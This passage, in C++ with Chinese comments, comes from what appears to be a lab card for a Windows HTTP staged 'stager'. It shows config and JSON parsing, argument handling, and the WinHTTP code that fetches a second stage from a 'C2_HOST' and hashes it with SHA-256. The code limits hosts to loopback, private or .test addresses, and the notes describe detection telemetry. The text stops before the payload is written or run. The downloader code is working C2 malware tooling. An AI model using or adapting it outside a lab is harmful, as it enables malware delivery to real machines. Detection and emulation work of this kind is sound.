本段实现配置读取与严格 JSON 解析：`read_file_limited` 用 Win32 API 区分「不存在」与「拒绝访问」，`valid_utf8` 拒绝非 UTF-8，`MiniJson` 拒绝 BOM、重复键、尾随内容并把顶层对象解析为 `std::map<std::string, Val>`。`--selftest` 之后的配置校验只读取解析结果，不解析未知字段的值语义。

```cpp
// HTTP分阶段stager.cpp 第 3/12 段：最小 JSON 解析器与 UTF-8/BOM 校验
// read_file_limited：读取 ≤1 MiB 的配置文件；输入 path 与是否显式指定，输出文件内容。
// 失败分支：不存在 E_ARG(1)（显式路径）或返回空（默认路径跳过）；拒绝访问 E_PERM(4)；超限 E_JSON(3)。
static std::string read_file_limited(const std::wstring& path, bool explicit_path) {
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        if (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND) {
            if (explicit_path) throw CardError(1, "E_ARG", "explicit config file not found");
            return "";                                             // 默认路径不存在时跳过文件层
        }
        if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "config read denied");
        throw CardError(1, "E_ARG", "config open failed: " + win_err(e));
    }
    std::string text;
    char buf[8192];
    for (;;) {
        DWORD got = 0;
        if (!ReadFile(h, buf, sizeof(buf), &got, nullptr)) {
            DWORD e = GetLastError(); CloseHandle(h);              // 先关闭句柄再抛错
            throw CardError(4, "E_PERM", "config read failed: " + win_err(e));
        }
        if (!got) break;                                           // got==0 表示读到文件尾
        if (text.size() + got > kMaxCfgBytes) { CloseHandle(h); throw CardError(3, "E_JSON", "config exceeds 1 MiB"); }
        text.append(buf, got);                                     // 累计到解析缓冲
    }
    CloseHandle(h);
    return text;
}
// valid_utf8：逐字节校验 UTF-8 序列合法性，拒绝非法前导字节、截断序列与越界码点。
static bool valid_utf8(const std::string& s) {
    for (size_t i = 0; i < s.size();) {
        unsigned char c = static_cast<unsigned char>(s[i]);
        if (c < 0x80) { ++i; continue; }                           // ASCII 单字节
        size_t n = (c >= 0xC2 && c <= 0xDF) ? 2 : (c >= 0xE0 && c <= 0xEF) ? 3 :
                   (c >= 0xF0 && c <= 0xF4) ? 4 : 0;
        if (!n || i + n > s.size()) return false;                  // 非法前导或长度不足
        for (size_t k = 1; k < n; ++k)
            if ((static_cast<unsigned char>(s[i + k]) & 0xC0) != 0x80) return false;
        if (c == 0xE0 && static_cast<unsigned char>(s[i + 1]) < 0xA0) return false;
        if (c == 0xED && static_cast<unsigned char>(s[i + 1]) > 0x9F) return false;
        if (c == 0xF0 && static_cast<unsigned char>(s[i + 1]) < 0x90) return false;
        if (c == 0xF4 && static_cast<unsigned char>(s[i + 1]) > 0x8F) return false;
        i += n;                                                    // 跳过完整多字节序列
    }
    return true;
}
// MiniJson：只解析配置所需的顶层对象；区分字符串/数字/布尔，检测重复键与尾随内容。
struct MiniJson {
    const std::string& s;                                          // text 存活至解析结束
    size_t i = 0;                                                  // 当前游标
    std::map<std::string, Val> fields;                             // 顶层字段集合
    explicit MiniJson(const std::string& text) : s(text) {}
    void ws() { while (i < s.size() && (s[i] == ' ' || s[i] == '\t' || s[i] == '\r' || s[i] == '\n')) ++i; }
    bool lit(const char* t) {                                      // 匹配 true/false/null 字面量
        size_t n = std::strlen(t);
        if (s.compare(i, n, t) != 0) return false;
        i += n; return true;
    }
    static void u8_append(std::string& out, uint32_t cp) {         // 把码点编码为 UTF-8
        if (cp < 0x80) out += static_cast<char>(cp);
        else if (cp < 0x800) { out += static_cast<char>(0xC0 | (cp >> 6)); out += static_cast<char>(0x80 | (cp & 0x3F)); }
        else if (cp < 0x10000) { out += static_cast<char>(0xE0 | (cp >> 12)); out += static_cast<char>(0x80 | ((cp >> 6) & 0x3F)); out += static_cast<char>(0x80 | (cp & 0x3F)); }
        else { out += static_cast<char>(0xF0 | (cp >> 18)); out += static_cast<char>(0x80 | ((cp >> 12) & 0x3F)); out += static_cast<char>(0x80 | ((cp >> 6) & 0x3F)); out += static_cast<char>(0x80 | (cp & 0x3F)); }
    }
    bool hex4(uint32_t& cp) {                                      // 读取 4 位十六进制码元供 \u 转义使用
        if (i + 4 > s.size()) return false;
        cp = 0;
        for (int k = 0; k < 4; ++k) {
            char h = s[i++]; cp <<= 4;                             // 逐位累积 16 位码元
            if (h >= '0' && h <= '9') cp |= static_cast<uint32_t>(h - '0');
            else if (h >= 'a' && h <= 'f') cp |= static_cast<uint32_t>(h - 'a' + 10);
            else if (h >= 'A' && h <= 'F') cp |= static_cast<uint32_t>(h - 'A' + 10);
            else return false;
        }
        return true;
    }
    bool str(std::string& out) {                                   // 解析带转义的 JSON 字符串
        if (i >= s.size() || s[i] != '"') return false;
        ++i; out.clear();
        while (i < s.size() && s[i] != '"') {
            unsigned char c = static_cast<unsigned char>(s[i]);
            if (c < 0x20) return false;                            // 字符串内不允许未转义控制字符
            if (c != '\\') { out += s[i++]; continue; }
            if (++i >= s.size()) return false;
            char e = s[i++];
            if (e == '"' || e == '\\' || e == '/') out += e;
            else if (e == 'b') out += '\b';
            else if (e == 'f') out += '\f';
            else if (e == 'n') out += '\n';
            else if (e == 'r') out += '\r';
            else if (e == 't') out += '\t';
            else if (e == 'u') {                                   // \uXXXX 含 UTF-16 代理对
                uint32_t cp = 0;
                if (!hex4(cp)) return false;
                if (cp >= 0xD800 && cp <= 0xDBFF && s.compare(i, 2, "\\u") == 0) {
                    i += 2; uint32_t lo = 0;
                    if (!hex4(lo) || lo < 0xDC00 || lo > 0xDFFF) return false;
                    cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00); // 合成补充平面码点
                }
                u8_append(out, cp);
            } else return false;
        }
        if (i >= s.size()) return false;
        ++i; return true;                                          // 消耗结束引号
    }
    bool value(Val& v, int depth = 0) {                            // 解析任意 JSON 值；未知嵌套结构跳过
        if (depth > 16) return false;                              // 防止深层嵌套栈溢出
        ws();
        if (i >= s.size()) return false;
        if (s[i] == '"') { v.str = true; return str(v.s); }
        if (s[i] == '{' || s[i] == '[') {                          // 未知对象/数组整体跳过
            char open = s[i++], close = (open == '{') ? '}' : ']';
            int nest = 1;
            while (i < s.size() && nest > 0) {
                if (s[i] == '"') { std::string tmp; if (!str(tmp)) return false; continue; }
                if (s[i] == open) ++nest;
                else if (s[i] == close) --nest;
                ++i;
            }
            return nest == 0;
        }
        if (lit("true")) { v.boolean = true; v.s = "true"; return true; }
        if (lit("false")) { v.boolean = true; v.s = "false"; return true; }
        if (lit("null")) { v.s = "null"; return true; }
        size_t start = i;                                          // 数字：仅收合法 JSON 数字字符
        if (s[i] == '-') ++i; if (i >= s.size() || !std::isdigit(static_cast<unsigned char>(s[i]))) return false;
        while (i < s.size() && std::isdigit(static_cast<unsigned char>(s[i]))) ++i;
        if (i < s.size() && s[i] == '.') { ++i; if (i >= s.size() || !std::isdigit(static_cast<unsigned char>(s[i]))) return false; while (i < s.size() && std::isdigit(static_cast<unsigned char>(s[i]))) ++i; }
        if (i < s.size() && (s[i] == 'e' || s[i] == 'E')) { ++i; if (i < s.size() && (s[i] == '+' || s[i] == '-')) ++i; if (i >= s.size() || !std::isdigit(static_cast<unsigned char>(s[i]))) return false; while (i < s.size() && std::isdigit(static_cast<unsigned char>(s[i]))) ++i; }
        v.num = true; v.s = s.substr(start, i - start); return true;
    }
    bool parse() {                                                 // 顶层必须是对象且无重复键、无尾随内容
        ws();
        if (i >= s.size() || s[i] != '{') return false;
        ++i; ws();
        if (i < s.size() && s[i] == '}') { ++i; ws(); return i == s.size(); }
        std::set<std::string> seen;
        for (;;) {
            ws(); std::string key;
            if (!str(key)) return false;
            if (!seen.insert(key).second) return false;            // 重复键按 E_JSON 拒绝
            ws(); if (i >= s.size() || s[i] != ':') return false;
            ++i; Val v;
            if (!value(v)) return false;
            fields[key] = v;
            ws(); if (i >= s.size()) return false;
            if (s[i] == '}') { ++i; break; }
            if (s[i] != ',') return false;
            ++i;
        }
        ws(); return i == s.size();                                // 拒绝尾随内容
    }
};
```
条件：见卡头前提；本段配置文件须为 UTF-8 无 BOM 且 ≤1 MiB，顶层 JSON 对象不含重复键；默认路径不存在时跳过文件层。
检测/噪声：仅 `CreateFileW`/`ReadFile` 读取受控目录内的配置文件；解析全程在内存中进行，不写文件、不发网络请求。

### 4. 命令行覆盖项、四层配置合并与范围校验

本段定义 `Args`（命令行显式覆盖项），实现 D02 第 3 节的四层合并与输入校验：域名/主机只允许回环、RFC 1918 私网或 `.test`，`<URI_STAGE2>` 与 `<STAGE2_PATH>` 拒绝危险字符，`<EXPECTED_SHA256>` 须为 64 位小写十六进制。类型不符归 `E_VERIFY`(3)，格式或范围非法归 `E_ARG`(1)。

```cpp
// HTTP分阶段stager.cpp 第 4/12 段：命令行覆盖项、四层配置合并与范围校验
// Args：保存命令行显式覆盖值；未给出的项由 load_config 依次回退到环境变量、JSON 与编译宏。
struct Args {
    std::string config, host, port, uri, expected, max_bytes, retries, path, level, timeout;
    bool has_config = false, has_host = false, has_port = false, has_uri = false;
    bool has_expected = false, has_max_bytes = false, has_retries = false;
    bool has_path = false, has_level = false, has_timeout = false, selftest = false, help = false;
};
// parse_u32_strict：严格解析十进制 uint32；含符号、空串、非数字或溢出一律返回 false。
static bool parse_u32_strict(const std::string& s, uint32_t& out) {
    if (s.empty() || s.size() > 10) return false;                  // 10 位十进制上限 4294967295
    uint64_t v = 0;
    for (char c : s) {
        if (c < '0' || c > '9') return false;                      // 拒绝正负号、空白与小数点
        v = v * 10 + static_cast<uint32_t>(c - '0');
    }
    if (v > 0xFFFFFFFFull) return false;
    out = static_cast<uint32_t>(v); return true;
}
// is_lab_host：仅允许本机回环、RFC 1918 私网 IPv4 字面量或 .test 保留域名，禁止公网地址。
static bool is_lab_host(const std::string& h) {
    if (h.empty() || h.size() > 253) return false;
    for (char c : h) {
        unsigned char u = static_cast<unsigned char>(c);
        if (!std::isalnum(u) && c != '.' && c != '-') return false;
    }
    if (h.size() > 5 && h.compare(h.size() - 5, 5, ".test") == 0) return true;
    unsigned a = 0, b = 0, c = 0, d = 0;
    char extra = 0;
    if (std::sscanf(h.c_str(), "%u.%u.%u.%u%c", &a, &b, &c, &d, &extra) != 4) return false;
    if (a > 255 || b > 255 || c > 255 || d > 255) return false;
    if (a == 127) return true;                                     // 回环 127.0.0.0/8
    if (a == 10) return true;                                      // 私网 10.0.0.0/8
    if (a == 172 && b >= 16 && b <= 31) return true;               // 私网 172.16.0.0/12
    if (a == 192 && b == 168) return true;                         // 私网 192.168.0.0/16
    return false;
}
// valid_uri：与 D02 <URI> 一致的轻量格式约束，供 WinHttpOpenRequest 的对象路径使用。
static bool valid_uri(const std::string& u) {
    if (u.empty() || u.size() > 256 || u[0] != '/' || u.find("//") != std::string::npos) return false;
    for (char c : u) {
        unsigned char x = static_cast<unsigned char>(c);
        bool ok = std::isalnum(x) || c == '.' || c == '_' || c == '~' || c == '/' || c == '-';
        if (!ok) return false;                                     // 禁止 ?、#、空格等
    }
    return true;
}
// valid_path：≤260 字符、非空、不含 .. 与 NUL，防止相对路径越出靶场工作目录。
static bool valid_path(const std::string& p) {
    if (p.empty() || p.size() > 260 || p.find("..") != std::string::npos ||
        p.find('\0') != std::string::npos) return false;
    return true;
}
// valid_sha256_hex：要求恰好 64 个小写十六进制字符，对应 BCryptFinishHash 的 32 字节输出。
static bool valid_sha256_hex(const std::string& s) {
    if (s.size() != 64) return false;
    for (char c : s)
        if (!((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f'))) return false;
    return true;
}
// hex_to_bytes：把已校验的 64 位小写十六进制串解成 32 字节摘要，供恒定时间比较。
static void hex_to_bytes(const std::string& s, uint8_t out[32]) {
    auto nib = [](char c) -> uint8_t {
        return static_cast<uint8_t>(c <= '9' ? c - '0' : c - 'a' + 10);
    };
    for (int i = 0; i < 32; ++i) out[i] = static_cast<uint8_t>((nib(s[2 * i]) << 4) | nib(s[2 * i + 1]));
}
// load_config：按 CLI > CSKF_* > JSON > 编译宏合并并校验；输入 Args，输出 Cfg 并设置 g_log_level。
// 失败分支：显式配置不存在 E_ARG(1)，读取被拒 E_PERM(4)，JSON 非法 E_JSON(3)，
// JSON 字段类型不符 E_VERIFY(3)，最终值格式/范围非法 E_ARG(1)。
static Cfg load_config(const Args& a) {
    Cfg c;
    c.selftest = a.selftest;                                       // --selftest 只读模式标记透传
    const char* envCfg = std::getenv("CSKF_CONFIG");
    c.cfg_explicit = a.has_config || (envCfg && *envCfg);         // 显式路径缺失按 E_ARG 处理
    c.cfg_path = a.has_config ? a.config : (envCfg && *envCfg) ? std::string(envCfg)
                                                              : std::string(CSKF_CONFIG_DEFAULT);
    if (!valid_path(c.cfg_path)) throw CardError(1, "E_ARG", "config path invalid");
    log_event(1, "INFO", "config.load", 0, "config layer resolved");
    std::map<std::string, Val> jf;
    std::string text = read_file_limited(to_wide(c.cfg_path), c.cfg_explicit);
    if (!text.empty()) {
        if (text.size() >= 3 && static_cast<unsigned char>(text[0]) == 0xEF &&
            static_cast<unsigned char>(text[1]) == 0xBB && static_cast<unsigned char>(text[2]) == 0xBF)
            throw CardError(3, "E_JSON", "UTF-8 BOM not allowed");
        if (!valid_utf8(text)) throw CardError(3, "E_JSON", "non-UTF-8 config");
        MiniJson j(text);
        if (!j.parse()) throw CardError(3, "E_JSON", "invalid JSON syntax or duplicate key");
        static const char* kKnown[] = { "c2_host", "c2_port", "uri_stage2", "expected_sha256",
                                        "max_stage2_bytes", "max_fetch_retries", "stage2_path", "log_level" };
        for (const auto& kv : j.fields) {                          // 未知字段只记一次 WARN，不打印字段值
            if (std::find(std::begin(kKnown), std::end(kKnown), kv.first.c_str()) == std::end(kKnown))
                log_event(2, "WARN", "config.unknown_field", 0, "ignoring unknown JSON field");
        }
        jf = j.fields;                                             // MiniJson 持有 text 引用，解析后仅拷贝值
    }
    // 字符串字段的 JSON 类型必须为 string；否则按 D02 归 E_VERIFY(3)。
    for (const char* key : { "c2_host", "uri_stage2", "expected_sha256", "stage2_path", "log_level" }) {
        auto it = jf.find(key);
        if (it != jf.end() && !it->second.str) throw CardError(3, "E_VERIFY", "config field must be a string");
    }
    for (const char* key : { "c2_port", "max_stage2_bytes", "max_fetch_retries" }) {
        auto it = jf.find(key);
        if (it != jf.end() && !it->second.num) throw CardError(3, "E_VERIFY", "config field must be a number");
    }
    auto pick = [&](const char* key, const char* env, const std::string& cli, bool hasCli,
                    const std::string& def) -> std::string {
        if (hasCli) return cli;                                    // 第 1 层：命令行
        const char* e = std::getenv(env);
        if (e && *e) return std::string(e);                        // 第 2 层：CSKF_* 环境变量
        auto it = jf.find(key);
        if (it != jf.end()) return it->second.s;                   // 第 3 层：JSON 字段
        return def;                                                // 第 4 层：编译期默认宏
    };
    c.host = pick("c2_host", "CSKF_C2_HOST", a.host, a.has_host, CSKF_C2_HOST_DEFAULT);
    c.uri = pick("uri_stage2", "CSKF_URI_STAGE2", a.uri, a.has_uri, CSKF_URI_STAGE2_DEFAULT);
    c.expected = pick("expected_sha256", "CSKF_EXPECTED_SHA256", a.expected, a.has_expected, CSKF_EXPECTED_SHA256_DEFAULT);
    c.stage2_path = pick("stage2_path", "CSKF_STAGE2_PATH", a.path, a.has_path, CSKF_STAGE2_PATH_DEFAULT);
    c.log_level = pick("log_level", "CSKF_LOG_LEVEL", a.level, a.has_level, CSKF_LOG_LEVEL_DEFAULT);
    uint32_t port = 0, maxBytes = 0, retries = 0;
    if (!parse_u32_strict(pick("c2_port", "CSKF_C2_PORT", a.port, a.has_port, "8443"), port) ||
        port < 1 || port > 65535) throw CardError(1, "E_ARG", "C2_PORT out of range 1..65535");
    if (!parse_u32_strict(pick("max_stage2_bytes", "CSKF_MAX_STAGE2_BYTES", a.max_bytes, a.has_max_bytes, "1048576"), maxBytes) ||
        maxBytes < 1024 || maxBytes > 4194304) throw CardError(1, "E_ARG", "MAX_STAGE2_BYTES out of range 1024..4194304");
    if (!parse_u32_strict(pick("max_fetch_retries", "CSKF_MAX_FETCH_RETRIES", a.retries, a.has_retries, "3"), retries) ||
        retries > 10) throw CardError(1, "E_ARG", "MAX_FETCH_RETRIES out of range 0..10");
    if (!is_lab_host(c.host)) throw CardError(1, "E_ARG", "C2_HOST must be loopback, RFC1918 or .test");
    if (!valid_uri(c.uri)) throw CardError(1, "E_ARG", "URI_STAGE2 format invalid");
    if (!valid_sha256_hex(c.expected)) throw CardError(1, "E_ARG", "EXPECTED_SHA256 must be 64 lowercase hex chars");
    if (!valid_path(c.stage2_path)) throw CardError(1, "E_ARG", "STAGE2_PATH format invalid");
    if (a.has_timeout) {
        uint32_t ms = 0;
        if (!parse_u32_strict(a.timeout, ms) || ms < 100 || ms > 120000)
            throw CardError(1, "E_ARG", "TIMEOUT_MS out of range 100..120000");
        c.timeout_ms = ms;                                         // 命令行专有超时项，不写入 JSON
    }
    int lv = level_of(c.log_level.c_str());
    if (lv < 0) throw CardError(1, "E_ARG", "LOG_LEVEL must be DEBUG/INFO/WARN/ERROR");
    c.port = static_cast<uint16_t>(port); c.max_bytes = maxBytes; c.retries = retries;
    g_log_level = lv;                                              // 合并完成后才启用最终日志阈值
    log_event(1, "INFO", "config.loaded", 0,
              "config loaded: host=" + c.host + " port=" + std::to_string(c.port) +
              " uri=" + c.uri + " max_bytes=" + std::to_string(c.max_bytes) +
              " retries=" + std::to_string(c.retries) + " log_level=" + c.log_level);
    return c;                                                      // 摘要与路径不写入日志
}
```
条件：见卡头前提；`<C2_HOST>` 仅限回环、RFC 1918 私网或 `.test`，`<MAX_STAGE2_BYTES>` 上限 4 MiB 与 D02 `<MAX_FRAME>` 对齐；默认 `./cskf.json` 不存在跳过文件层。
检测/噪声：无独立可观测行为，随主流程（配置读取）触发；`config.loaded` 只记主机、端口、路径、长度上限与重试数，不打印摘要全文或配置原文。

### 5. 命令行解析与只读自检

本段实现 `parse_args`（逐项解析 `--config`、`--c2-host`、`--c2-port`、`--uri-stage2`、`--expected-sha256`、`--max-stage2-bytes`、`--max-fetch-retries`、`--stage2-path`、`--log-level`、`--timeout-ms`、`--selftest`、`--help`）与 `run_selftest`。`run_selftest` 只输出合并后的格式与范围摘要，不调用 WinHTTP、BCrypt 或写文件。

```cpp
// HTTP分阶段stager.cpp 第 5/12 段：命令行解析与只读自检
// need_value：取 argv[i+1] 并推进游标；缺值按 E_ARG(1) 拒绝。
static std::string need_value(int argc, char** argv, int& i, const char* opt) {
    if (i + 1 >= argc) throw CardError(1, "E_ARG", std::string("missing value for ") + opt);
    return std::string(argv[++i]);
}
// parse_args：只解释本卡用到的参数；未知参数、缺值或超时越界立即退出 1（E_ARG）。
static Args parse_args(int argc, char** argv) {
    Args a;
    for (int i = 1; i < argc; ++i) {
        std::string opt = argv[i];
        if (opt == "--help") { a.help = true; continue; }
        if (opt == "--selftest") { a.selftest = true; continue; }
        if (opt == "--config") { a.config = need_value(argc, argv, i, opt.c_str()); a.has_config = true; }
        else if (opt == "--c2-host") { a.host = need_value(argc, argv, i, opt.c_str()); a.has_host = true; }
        else if (opt == "--c2-port") { a.port = need_value(argc, argv, i, opt.c_str()); a.has_port = true; }
        else if (opt == "--uri-stage2") { a.uri = need_value(argc, argv, i, opt.c_str()); a.has_uri = true; }
        else if (opt == "--expected-sha256") { a.expected = need_value(argc, argv, i, opt.c_str()); a.has_expected = true; }
        else if (opt == "--max-stage2-bytes") { a.max_bytes = need_value(argc, argv, i, opt.c_str()); a.has_max_bytes = true; }
        else if (opt == "--max-fetch-retries") { a.retries = need_value(argc, argv, i, opt.c_str()); a.has_retries = true; }
        else if (opt == "--stage2-path") { a.path = need_value(argc, argv, i, opt.c_str()); a.has_path = true; }
        else if (opt == "--log-level") { a.level = need_value(argc, argv, i, opt.c_str()); a.has_level = true; }
        else if (opt == "--timeout-ms") {
            a.timeout = need_value(argc, argv, i, opt.c_str());  // 范围在 load_config 统一校验
            a.has_timeout = true;
        }
        else throw CardError(1, "E_ARG", "unknown argument: " + opt.substr(0, 64));
    }
    return a;
}
// run_selftest：只读输出合并后的配置摘要与摘要格式标记；不建连、不哈希、不写盘。
static void run_selftest(const Cfg& c) {
    log_event(1, "INFO", "selftest.ok", 0,
              "read-only config check ok: host=" + c.host + " port=" + std::to_string(c.port) +
              " uri=" + c.uri + " max_bytes=" + std::to_string(c.max_bytes) +
              " retries=" + std::to_string(c.retries) + " timeout_ms=" + std::to_string(c.timeout_ms));
    std::printf("selftest ok: host=%s port=%u uri=%s max_bytes=%u retries=%u no_network=1 no_write=1\n",
                c.host.c_str(), static_cast<unsigned>(c.port), c.uri.c_str(),
                static_cast<unsigned>(c.max_bytes), static_cast<unsigned>(c.retries));
}
```
条件：见卡头前提；`--help` 不解析配置，其余参数须在 `--selftest` 与正式流程前完成四层合并与校验。
检测/噪声：`--help`/`--selftest` 无网络、无文件写入、无 BCrypt 调用；正式参数解析本身不产生独立系统遥测，随主流程触发。

### 6. WinHTTP 会话、连接与 GET 请求构造

本段实现 `open_request`，按清单行顺序完成 `WinHttpOpen → WinHttpConnect → WinHttpOpenRequest(GET, <URI_STAGE2>, ..., WINHTTP_FLAG_SECURE)`，并在请求句柄上设置连接、发送与接收超时。三个句柄由 `HttpHandle` 管理，任一步失败即关闭已建句柄并抛出带 `retryable` 标记的 `CardError`。

```cpp
// HTTP分阶段stager.cpp 第 6/12 段：WinHTTP 会话、连接与 GET 请求构造
// check_winhttp：把 WinHTTP 布尔返回与 GetLastError 转为带退出码、短码与 retryable 的 CardError。
// 12175（TLS 校验失败）不重试，12002（超时）与其他网络错误允许重拉。
static void check_winhttp(BOOL ok, const char* step) {
    if (ok) return;                                                // 成功直接返回
    DWORD e = GetLastError();
    const char* sc = short_for_winhttp(e);
    bool retry = (e != ERROR_WINHTTP_SECURE_FAILURE);               // 证书不受信重拉无意义
    throw CardError(exit_of(sc), sc, std::string(step) + ": " + win_err(e), retry);
}
// open_request：建立会话/连接/请求三层句柄并设置三项超时；输入 Cfg，输出三个 HttpHandle。
// 失败分支：句柄创建或超时设置失败按 check_winhttp 分类抛出；已建句柄由 HttpHandle 析构回收。
static void open_request(const Cfg& c, HttpHandle& sess, HttpHandle& conn, HttpHandle& req) {
    std::wstring whost = to_wide(c.host), wuri = to_wide(c.uri);  // 一次性转换供 WinHTTP 使用
    sess.reset(WinHttpOpen(kAgent, WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                           WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0));
    check_winhttp(sess.h != nullptr, "WinHttpOpen");               // 会话句柄是所有后续调用的前提
    conn.reset(WinHttpConnect(sess.h, whost.c_str(), c.port, 0));
    check_winhttp(conn.h != nullptr, "WinHttpConnect");            // 端口与主机在此确定，不发握手
    req.reset(WinHttpOpenRequest(conn.h, L"GET", wuri.c_str(), nullptr,
                                 WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES,
                                 WINHTTP_FLAG_SECURE));            // 强制 HTTPS 与证书链/主机名校验
    check_winhttp(req.h != nullptr, "WinHttpOpenRequest");
    DWORD t = c.timeout_ms;                                        // 三项超时共用 --timeout-ms
    check_winhttp(WinHttpSetOption(req.h, WINHTTP_OPTION_CONNECT_TIMEOUT, &t, sizeof(t)),
                  "WinHttpSetOption(CONNECT_TIMEOUT)");
    check_winhttp(WinHttpSetOption(req.h, WINHTTP_OPTION_SEND_TIMEOUT, &t, sizeof(t)),
                  "WinHttpSetOption(SEND_TIMEOUT)");
    check_winhttp(WinHttpSetOption(req.h, WINHTTP_OPTION_RECEIVE_TIMEOUT, &t, sizeof(t)),
                  "WinHttpSetOption(RECEIVE_TIMEOUT)");            // 限制响应头与 Body 等待时间
    log_event(1, "INFO", "stage2.request.begin", 0,
              "GET request prepared: " + c.uri + " secure=1 timeout_ms=" + std::to_string(c.timeout_ms),
              "", c.host + ":" + std::to_string(c.port));
}
```
条件：见卡头前提；测试 CA 须已导入当前用户 `Root` 且服务端证书 SAN 含 `<C2_HOST>`，本卡不设置忽略证书错误标志；`WinHttpOpen` 使用系统默认代理配置。
检测/噪声：`WinHttpOpen`/`WinHttpConnect`/`WinHttpOpenRequest` 不产生 TCP/TLS 流量；随后 `WinHttpSendRequest` 才触发 Schannel 握手与 Sysmon 3/22 可观测事件。

### 7. 发送请求、状态码与 Content-Length 预判

本段实现 `send_and_check_headers`：`WinHttpSendRequest` 触发 TLS 握手并发送 GET，`WinHttpReceiveResponse` 读取响应头，随后用 `WinHttpQueryHeaders` 校验状态码须为 200 并预判 `Content-Length`。`Content-Length` 超 `<MAX_STAGE2_BYTES>` 立即拒绝且不重试；404 等可重试状态抛出 `retryable=true`。

```cpp
// HTTP分阶段stager.cpp 第 7/12 段：发送请求、状态码与 Content-Length 预判
// send_and_check_headers：触发 GET 握手并核对状态码与声明长度；输入 Cfg 与请求句柄，输出声明长度与是否存在。
// 失败分支：200 且 Content-Length 超限 E_FRAME(3, 不重试)；413 E_FRAME(3, 不重试)；
// 401/403 E_AUTH(4)；404 E_NOT_FOUND(1, 可重试)；其他非 200 E_INTERNAL(2, 可重试)。
static void send_and_check_headers(const Cfg& c, HANDLE hReq, DWORD& declaredLen, bool& hasLen) {
    check_winhttp(WinHttpSendRequest(hReq, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                                     WINHTTP_NO_REQUEST_DATA, 0, 0, 0),
                  "WinHttpSendRequest");                           // 首个触发 TCP/TLS 握手的调用
    check_winhttp(WinHttpReceiveResponse(hReq, nullptr), "WinHttpReceiveResponse");
    DWORD status = 0, len = sizeof(status);
    if (!WinHttpQueryHeaders(hReq, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                             WINHTTP_HEADER_NAME_BY_INDEX, &status, &len, WINHTTP_NO_HEADER_INDEX))
        check_winhttp(FALSE, "WinHttpQueryHeaders(STATUS_CODE)");
    log_event(1, "INFO", "http.status", 0, "HTTP status received: " + std::to_string(status),
              "", c.host + ":" + std::to_string(c.port));
    if (status == 413) throw CardError(3, "E_FRAME", "server returned 413", false); // 服务端已拒收
    if (status != 200) {
        const char* sc = (status == 404) ? "E_NOT_FOUND" :
                         (status == 401 || status == 403) ? "E_AUTH" : "E_INTERNAL";
        throw CardError(exit_of(sc), sc, "unexpected HTTP status: " + std::to_string(status), true);
    }
    declaredLen = 0; hasLen = false; len = sizeof(declaredLen);
    if (WinHttpQueryHeaders(hReq, WINHTTP_QUERY_CONTENT_LENGTH | WINHTTP_QUERY_FLAG_NUMBER,
                            WINHTTP_HEADER_NAME_BY_INDEX, &declaredLen, &len, WINHTTP_NO_HEADER_INDEX)) {
        hasLen = true;                                             // 头存在：先做上限预判
        if (declaredLen > c.max_bytes) {
            log_event(2, "WARN", "stage2.length_rejected", 3,
                      "Content-Length exceeds MAX_STAGE2_BYTES; reject without reading",
                      "E_FRAME: declared length too large", c.host + ":" + std::to_string(c.port),
                      static_cast<int>(declaredLen));
            throw CardError(3, "E_FRAME", "Content-Length exceeds MAX_STAGE2_BYTES", false);
        }
    } else if (GetLastError() != ERROR_WINHTTP_HEADER_NOT_FOUND) {
        check_winhttp(FALSE, "WinHttpQueryHeaders(CONTENT_LENGTH)"); // 缺失头允许分块传输，其余属错误
    }
    // 声明长度合法或缺失时才进入 WinHttpReadData 循环；上限仍由流式读取兜底。
}
```
条件：见卡头前提；`WINHTTP_QUERY_FLAG_NUMBER` 要求服务端 `Content-Length` 为 32 位无符号整数，与 ≤4 MiB 上限匹配；分块传输无该头时仍受读流上限约束。
检测/噪声：`WinHttpSendRequest` 在回环靶场产生一条 GET `<URI_STAGE2>` 的 TLS 请求，代理/Zeek 可见 `http.uri` 与 TLS SNI；`http.status` 与 `stage2.length_rejected` 是程序自产日志，不含响应体。

### 8. BCrypt 滚动 SHA-256 与恒定时间比较

本段实现 `Sha256Rolling`（RAII 封装 `BCryptOpenAlgorithmProvider(BCRYPT_SHA256_ALGORITHM)`、`BCryptCreateHash`、`BCryptHashData`、`BCryptFinishHash` 与句柄释放）及 `ct_equal32`（逐字节累积异或差、不提前返回）。`hex8` 只取摘要前 8 位十六进制用于日志，避免打印完整摘要或载荷。

```cpp
// HTTP分阶段stager.cpp 第 8/12 段：BCrypt 滚动 SHA-256 与恒定时间比较
// hex8：把摘要前 4 字节格式化为 8 位小写十六进制，仅用于日志前缀标注。
static std::string hex8(const uint8_t d[32]) {
    char b[16];
    std::snprintf(b, sizeof(b), "%02x%02x%02x%02x", d[0], d[1], d[2], d[3]);
    return b;
}
// ct_equal32：32 字节恒定时间比较；累积每字节差异而不按首字节提前退出。
static bool ct_equal32(const uint8_t a[32], const uint8_t b[32]) {
    volatile uint8_t diff = 0;                                     // volatile 抑制编译器提前短路优化
    for (int i = 0; i < 32; ++i) diff |= static_cast<uint8_t>(a[i] ^ b[i]);
    return diff == 0;
}
// Sha256Rolling：按块喂入数据的 SHA-256 计算器；析构时先释放哈希句柄再释放算法提供者。
struct Sha256Rolling {
    BCRYPT_ALG_HANDLE alg = nullptr;                               // BCrypt 算法提供者句柄
    BCRYPT_HASH_HANDLE hash = nullptr;                             // 滚动哈希对象句柄
    Sha256Rolling() {
        NTSTATUS st = BCryptOpenAlgorithmProvider(&alg, BCRYPT_SHA256_ALGORITHM, nullptr, 0);
        if (!BCRYPT_SUCCESS(st)) throw CardError(2, "E_INTERNAL", "BCryptOpenAlgorithmProvider failed");
        st = BCryptCreateHash(alg, &hash, nullptr, 0, nullptr, 0, 0);
        if (!BCRYPT_SUCCESS(st)) throw CardError(2, "E_INTERNAL", "BCryptCreateHash failed");
    }
